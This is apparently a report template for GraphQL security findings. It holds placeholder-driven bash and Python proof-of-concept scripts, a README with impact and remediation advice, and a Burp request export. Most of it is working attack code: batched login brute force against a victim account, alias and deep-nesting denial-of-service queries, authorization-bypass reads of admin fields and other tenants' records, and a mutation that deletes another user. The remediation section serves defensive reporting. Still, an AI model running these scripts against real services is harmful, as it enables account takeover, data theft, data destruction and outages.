---
type: graphql
---

# GraphQL PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
# Vulnerability: GraphQL — {ATTACK_CATEGORY} on {ENDPOINT}
# Categories: A=introspection, B=batching, C=alias_overload, D=field_authz,
#             E=global_id_idor, F=nested_dos, G=mutation_authz, H=stack_trace
set -euo pipefail

TARGET="https://{TARGET_HOST}"
GRAPHQL_ENDPOINT="{GRAPHQL_ENDPOINT}"        # e.g. /graphql
USER_TOKEN="{USER_TOKEN}"                     # low-privilege bearer
ATTACK_CATEGORY="{ATTACK_CATEGORY}"

POST_GQL='curl -sS -X POST -H "Content-Type: application/json" -H "Authorization: Bearer ${USER_TOKEN}" "${TARGET}${GRAPHQL_ENDPOINT}"'

attack_introspection() {
  echo "=== Category A: introspection ==="
  eval $POST_GQL -d '{"query":"{ __schema { types { name fields { name } } } }"}' | tee /tmp/introspection.json
  COUNT=$(jq '.data.__schema.types | length' /tmp/introspection.json 2>/dev/null || echo 0)
  echo "schema types: $COUNT"
  [[ "$COUNT" -gt 5 ]] && echo "[VULNERABLE] introspection enabled" && return 0
  echo "[NOT_VULNERABLE] introspection blocked"; return 1
}

attack_batching() {
  echo "=== Category B: batching brute-force ==="
  python3 - <<'PYEOF' | tee /tmp/batch.json
import json, requests, os
target = os.environ["TARGET"] + os.environ["GRAPHQL_ENDPOINT"]
batch = [{"query": f'mutation {{ login(email:"victim@x", pw:"pw{i}") {{ token }} }}'} for i in range(50)]
r = requests.post(target, json=batch, headers={"Authorization": f"Bearer {os.environ.get('USER_TOKEN','')}"})
print(json.dumps({"status": r.status_code, "responses": len(r.json()) if r.ok else 0, "any_success": any(d.get("data",{}).get("login",{}) and d["data"]["login"].get("token") for d in r.json()) if r.ok else False}))
PYEOF
  ANY_SUCCESS=$(jq -r '.any_success' /tmp/batch.json)
  RESPONSES=$(jq -r '.responses' /tmp/batch.json)
  if [[ "$RESPONSES" -ge 10 && "$ANY_SUCCESS" == "true" ]]; then
    echo "[VULNERABLE] batched login succeeded"; return 0
  fi
  echo "[NOT_VULNERABLE] batching blocked or no auth bypass"; return 1
}

attack_alias_overload() {
  echo "=== Category C: alias overload ==="
  ALIASES=$(python3 -c 'print(" ".join([f"a{i}: user(id:\"1\") {{ email }}" for i in range(100)]))')
  T0=$(date +%s%N)
  eval $POST_GQL -d "{\"query\":\"{ $ALIASES }\"}" > /tmp/alias.json
  T1=$(date +%s%N)
  ELAPSED_MS=$(( (T1 - T0) / 1000000 ))
  echo "elapsed=${ELAPSED_MS}ms"
  [[ "$ELAPSED_MS" -gt 2000 ]] && echo "[VULNERABLE] alias amplification" && return 0
  echo "[NOT_VULNERABLE] alias limit enforced"; return 1
}

attack_field_authz() {
  echo "=== Category D: field-level authz bypass ==="
  eval $POST_GQL -d '{"query":"{ user(id:\"1\") { email isAdmin internalNotes salaryUSD apiKey } }"}' | tee /tmp/field.json
  ADMIN_FIELD=$(jq -r '.data.user.isAdmin // .data.user.salaryUSD // .data.user.apiKey // empty' /tmp/field.json 2>/dev/null)
  if [[ -n "$ADMIN_FIELD" && "$ADMIN_FIELD" != "null" ]]; then
    echo "[VULNERABLE] admin-only field returned: $ADMIN_FIELD"; return 0
  fi
  echo "[NOT_VULNERABLE] field authz enforced"; return 1
}

attack_global_id_idor() {
  echo "=== Category E: global ID IDOR ==="
  VICTIM_GLOBAL_ID="{VICTIM_GLOBAL_ID}"
  eval $POST_GQL -d "{\"query\":\"{ node(id:\\\"$VICTIM_GLOBAL_ID\\\") { ... on User { email phone } } }\"}" | tee /tmp/idor.json
  EMAIL=$(jq -r '.data.node.email // empty' /tmp/idor.json 2>/dev/null)
  if [[ -n "$EMAIL" && "$EMAIL" != "null" ]]; then
    echo "[VULNERABLE] cross-tenant global ID resolved: $EMAIL"; return 0
  fi
  echo "[NOT_VULNERABLE] global ID authz enforced"; return 1
}

attack_nested_dos() {
  echo "=== Category F: deep nested DoS ==="
  QUERY="{ user(id:1) {"
  CLOSE="}"
  for i in 1 2 3 4 5 6 7 8 9 10; do
    QUERY="$QUERY friends {"
    CLOSE=" }$CLOSE"
  done
  QUERY="$QUERY name$CLOSE"
  T0=$(date +%s%N)
  eval $POST_GQL -d "{\"query\":\"$QUERY\"}" > /tmp/dos.json
  T1=$(date +%s%N)
  ELAPSED_MS=$(( (T1 - T0) / 1000000 ))
  echo "elapsed=${ELAPSED_MS}ms"
  [[ "$ELAPSED_MS" -gt 5000 ]] && echo "[VULNERABLE] deep nested query took ${ELAPSED_MS}ms" && return 0
  echo "[NOT_VULNERABLE] depth limit enforced"; return 1
}

attack_mutation_authz() {
  echo "=== Category G: mutation authz bypass ==="
  TARGET_USER_ID="{TARGET_USER_ID}"
  eval $POST_GQL -d "{\"query\":\"mutation { deleteUser(id:\\\"$TARGET_USER_ID\\\") { success } }\"}" | tee /tmp/mut.json
  SUCCESS=$(jq -r '.data.deleteUser.success // false' /tmp/mut.json 2>/dev/null)
  if [[ "$SUCCESS" == "true" ]]; then
    echo "[VULNERABLE] mutation accepted with low-priv role"; return 0
  fi
  echo "[NOT_VULNERABLE] mutation authz enforced"; return 1
}

attack_stack_trace() {
  echo "=== Category H: stack trace leak ==="
  eval $POST_GQL -d '{"query":"{ user(id:null) { email } }"}' | tee /tmp/stack.json
  if jq -r '.errors[]?.message' /tmp/stack.json | grep -qE '\.js|\.py|\.go|\.rb|line [0-9]+|at [A-Z]'; then
    echo "[VULNERABLE] stack trace exposed"; return 0
  fi
  echo "[NOT_VULNERABLE] errors sanitized"; return 1
}

export TARGET GRAPHQL_ENDPOINT USER_TOKEN
case "$ATTACK_CATEGORY" in
  A) attack_introspection ;;
  B) attack_batching ;;
  C) attack_alias_overload ;;
  D) attack_field_authz ;;
  E) attack_global_id_idor ;;
  F) attack_nested_dos ;;
  G) attack_mutation_authz ;;
  H) attack_stack_trace ;;
  *) echo "Unknown category: $ATTACK_CATEGORY"; exit 1 ;;
esac
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

GraphQL vulnerability — Category {ATTACK_CATEGORY} on {ENDPOINT}
"""
import base64
import json
import sys
import time

import requests

TARGET = "https://{TARGET_HOST}"
GRAPHQL_ENDPOINT = "{GRAPHQL_ENDPOINT}"
USER_TOKEN = "{USER_TOKEN}"
CATEGORY = "{ATTACK_CATEGORY}"
VICTIM_GLOBAL_ID = "{VICTIM_GLOBAL_ID}"
TARGET_USER_ID = "{TARGET_USER_ID}"


HEADERS = {"Authorization": f"Bearer {USER_TOKEN}", "Content-Type": "application/json"}
ENDPOINT = TARGET + GRAPHQL_ENDPOINT


def gql(query, variables=None) -> requests.Response:
    return requests.post(ENDPOINT, json={"query": query, "variables": variables or {}}, headers=HEADERS, timeout=30)


def category_a():
    r = gql("{ __schema { types { name fields { name type { name } } } } }")
    types = r.json().get("data", {}).get("__schema", {}).get("types", [])
    print(f"[introspection] returned {len(types)} types")
    return len(types) > 5


def category_b():
    batch = [{"query": f'mutation {{ login(email:"victim@x", pw:"pw{i}") {{ token }} }}'} for i in range(50)]
    r = requests.post(ENDPOINT, json=batch, headers=HEADERS, timeout=30)
    print(f"[batch] status={r.status_code} responses={len(r.json()) if r.ok else 0}")
    if not r.ok:
        return False
    body = r.json()
    return any((d.get("data", {}).get("login") or {}).get("token") for d in body)


def category_c():
    aliases = " ".join(f'a{i}: user(id:"1") {{ email }}' for i in range(100))
    t0 = time.time()
    r = gql("{ " + aliases + " }")
    elapsed = (time.time() - t0) * 1000
    print(f"[alias] elapsed={elapsed:.0f}ms status={r.status_code}")
    return elapsed > 2000 and r.status_code == 200


def category_d():
    r = gql('{ user(id:"1") { email isAdmin internalNotes salaryUSD apiKey } }')
    user = r.json().get("data", {}).get("user", {}) or {}
    leaked = {k: v for k, v in user.items() if k in ("isAdmin", "internalNotes", "salaryUSD", "apiKey") and v}
    print(f"[field_authz] leaked={leaked}")
    return bool(leaked)


def category_e():
    q = '{ node(id:"' + VICTIM_GLOBAL_ID + '") { ... on User { email phone } } }'
    r = gql(q)
    node = r.json().get("data", {}).get("node") or {}
    print(f"[global_id_idor] node={node}")
    return bool(node.get("email"))


def category_f():
    q = "{ user(id:1) " + "{ friends " * 10 + "{ name }" + " }" * 10 + " }"
    t0 = time.time()
    r = gql(q)
    elapsed = (time.time() - t0) * 1000
    print(f"[nested_dos] elapsed={elapsed:.0f}ms status={r.status_code}")
    return elapsed > 5000 and r.status_code == 200


def category_g():
    r = gql(f'mutation {{ deleteUser(id:"{TARGET_USER_ID}") {{ success }} }}')
    success = (r.json().get("data", {}).get("deleteUser") or {}).get("success", False)
    print(f"[mutation_authz] success={success}")
    return bool(success)


def category_h():
    r = gql("{ user(id:null) { email } }")
    errors = r.json().get("errors") or []
    leaked = any(
        any(p in (e.get("message", "") or "") for p in (".js", ".py", ".go", ".rb", "line ", "at /"))
        or e.get("extensions", {}).get("stacktrace")
        for e in errors
    )
    print(f"[stack_trace] errors_sample={[e.get('message','')[:200] for e in errors[:2]]}")
    return leaked


def main() -> int:
    runners = {"A": category_a, "B": category_b, "C": category_c, "D": category_d,
               "E": category_e, "F": category_f, "G": category_g, "H": category_h}
    fn = runners.get(CATEGORY)
    if not fn:
        print(f"[ERROR] unknown category: {CATEGORY}")
        return 2
    if fn():
        print(f"\n[VULNERABLE] Category {CATEGORY} confirmed")
        return 0
    print(f"\n[NOT_VULNERABLE] Category {CATEGORY} not exploitable")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: GraphQL — {ATTACK_CATEGORY_NAME}
**Severity**: {SEVERITY}
**Endpoint**: `POST {GRAPHQL_ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The GraphQL endpoint at `{GRAPHQL_ENDPOINT}` is vulnerable to **{ATTACK_CATEGORY_NAME}**,
allowing {IMPACT_SHORT}.

| Category | Description |
|----------|-------------|
| A | Introspection enabled in production |
| B | Batched mutations bypass rate-limiting (login brute-force) |
| C | Alias overload causes resource amplification |
| D | Field-level authorization not enforced (admin fields readable) |
| E | Global ID IDOR (Relay schema) — cross-tenant data exposure |
| F | Deep nested queries cause DoS |
| G | Mutation authorization not enforced (write via read role) |
| H | Resolver errors leak stack traces / file paths |

## Reproduction

### Prerequisites
1. Low-privilege auth token (`{USER_TOKEN}`)
2. (For Category E) a known victim global ID (`{VICTIM_GLOBAL_ID}` — base64-encoded `User:victimXXX`)
3. (For Category G) a victim user ID (`{TARGET_USER_ID}`)
4. `python3 + requests` (for poc.py) or `curl + jq + python3` (for poc.sh)

### Steps
1. Fill placeholders in `poc.py`, set `CATEGORY = "{ATTACK_CATEGORY}"`.
2. Run: `python3 poc.py`.

### Expected output
```
[VULNERABLE] Category {ATTACK_CATEGORY} confirmed
```

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Information disclosure**: full schema (Category A) → entire attack surface mapping; admin fields (Category D) → privileged data exposure
- **Brute-force at scale** (Category B): single HTTP request = N login attempts = effective rate-limit bypass
- **DoS** (Categories C/F): single request → multi-second CPU/memory consumption → easy denial of service
- **Data breach** (Categories E/D/G): cross-tenant PII exposure or unauthorized writes
- **Internal disclosure** (Category H): file paths / framework versions / DB query structure leak from error stacks

## Suggested Fix

### General
- **Disable introspection in production** (Category A): toggle in Apollo / graphql-yoga config
- **Cost analysis & query depth limit**: max depth 5-10, max complexity 1000 (e.g. `graphql-cost-analysis`)
- **Limit aliases per request**: max 15-30 aliases
- **Disable batching** in production unless explicitly needed; if needed, count batched queries against rate-limit

### Authorization
- **Field-level authorization** (Category D): use directives like `@auth(requires:ADMIN)` on every privileged field; default-deny
- **Global ID validation** (Category E): in `node(id)` resolver, verify the resolved entity belongs to the requesting user/tenant
- **Mutation authorization** (Category G): per-mutation auth check; never rely on absence of mutation in schema

### Errors
- **Sanitize error messages** (Category H): production env should mask stack traces; only generic "Internal server error" should reach client. Log full stack to server logs.
- **Disable suggestion hints**: `graphql.formatError` should not return field suggestions in production
```

## burp.xml

```xml
<?xml version="1.0"?>
<!DOCTYPE items [<!ELEMENT items (item)*> <!ELEMENT item (time, url, host, port, protocol, method, path, extension, request, status, responselength, mimetype, response, comment)>]>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{GRAPHQL_ENDPOINT}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>POST</method>
    <path>{GRAPHQL_ENDPOINT}</path>
    <request base64="false"><![CDATA[POST {GRAPHQL_ENDPOINT} HTTP/1.1
Host: {TARGET_HOST}
Authorization: Bearer {USER_TOKEN}
Content-Type: application/json
Accept: application/json

{POC_QUERY_BODY}
]]></request>
    <comment>GraphQL Category {ATTACK_CATEGORY} — {ATTACK_CATEGORY_NAME}</comment>
  </item>
</items>
```
